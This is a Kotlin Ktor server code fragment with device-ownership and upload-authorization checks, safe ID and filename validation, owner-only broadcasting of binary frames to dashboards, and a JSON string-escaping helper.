suspend fun broadcastBinaryToDashboards(data: ByteArray, deviceId: String) {
    val ownerId = deviceOwnerCache[deviceId]
    for ((dash, userId) in dashboardSessions) {
        val canReceive = when {
            userId == 0  -> false           // unauthenticated dashboards never receive binary frames
            ownerId == null -> false        // unlinked device: nobody sees it
            else -> userId == ownerId       // only the owner
        }
        if (canReceive) {
            try { dash.send(Frame.Binary(true, data)) }
            catch (e: Exception) { dashboardSessions.remove(dash) }
        }
    }
}

private val SAFE_ID_REGEX = Regex("^[a-zA-Z0-9_-]{1,128}$")
private val SAFE_FILENAME_REGEX = Regex("^[a-zA-Z0-9._-]{1,255}$")

fun isSafeId(id: String) = SAFE_ID_REGEX.matches(id)
fun isSafeFilename(name: String) = SAFE_FILENAME_REGEX.matches(name) && !name.contains("..")

// Verify a media-upload request for `deviceId` is allowed: either a dashboard session that
// owns the device, or a valid `linkToken` (used by the Android app itself, which has no
// session cookie) belonging to the device's owner. Responds 401/403 and returns false if not.
// A linkToken never reassigns an already-owned device to a different account (mirrors the
// same rule enforced on the /ws/device WebSocket) — it only claims brand-new/unlinked devices.
suspend fun assertUploadAllowed(call: io.ktor.server.application.ApplicationCall, deviceId: String): Boolean {
    val lt = call.request.queryParameters["linkToken"]?.trim()
    val sessionUserId = getSessionUserId(call)
    if (sessionUserId == null && lt.isNullOrBlank()) {
        call.respondText("""{"error":"Não autenticado"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.Unauthorized)
        return false
    }
    if (sessionUserId != null) {
        // Check DevicesTable first, then GravadorDevicesTable
        val ownerId = deviceOwnerCache[deviceId]
            ?: transaction { DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId) }
            ?: transaction { GravadorDevicesTable.select { GravadorDevicesTable.deviceToken eq deviceId }.firstOrNull()?.get(GravadorDevicesTable.ownerId) }
        if (ownerId == null || ownerId != sessionUserId) {
            call.respondText("""{"error":"Acesso negado"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.Forbidden)
            return false
        }
        return true
    }
    val ownerUserId = transaction { UsersTable.select { UsersTable.linkToken eq lt!! }.firstOrNull()?.get(UsersTable.id) }
    if (ownerUserId == null) {
        call.respondText("""{"error":"Token inválido"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.Unauthorized)
        return false
    }
    // Check if it's a Gravador device token
    val gravadorOwner = transaction { GravadorDevicesTable.select { GravadorDevicesTable.deviceToken eq deviceId }.firstOrNull()?.get(GravadorDevicesTable.ownerId) }
    if (gravadorOwner != null) {
        if (gravadorOwner != ownerUserId) {
            call.respondText("""{"error":"Acesso negado"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.Forbidden)
            return false
        }
        return true
    }
    val existingOwnerId = transaction { DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId) }
    if (existingOwnerId != null && existingOwnerId != ownerUserId) {
        call.respondText("""{"error":"Acesso negado"}""", io.ktor.http.ContentType.Application.Json, io.ktor.http.HttpStatusCode.Forbidden)
        return false
    }
    deviceOwnerCache[deviceId] = existingOwnerId ?: ownerUserId
    return true
}

// Verify the authenticated caller owns the given device — responds 401/403 and returns false if not
suspend fun assertDeviceOwner(call: io.ktor.server.application.ApplicationCall, deviceId: String): Boolean {
    val userId = getSessionUserId(call)
        ?: run { call.respond(io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado")); return false }
    val ownerId = deviceOwnerCache[deviceId] ?: transaction {
        DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
    }
    if (ownerId == null || ownerId != userId) {
        call.respond(io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))
        return false
    }
    return true
}

// Helper extension
fun kotlinx.serialization.json.JsonElement.asObjectOrNull() = this as? kotlinx.serialization.json.JsonObject

// Encode a String as a JSON string literal (with escaping)
fun Json.encodeToString(value: String): String = buildString {
    append('"')
    value.forEach { c ->
        when (c) {
            '"'  -> append("\\\"")
            '\\' -> append("\\\\")
            '\n' -> append("\\n")
            '\r' -> append("\\r")
            '\t' -> append("\\t")
            else -> append(c)
        }
    }
    append('"')
}
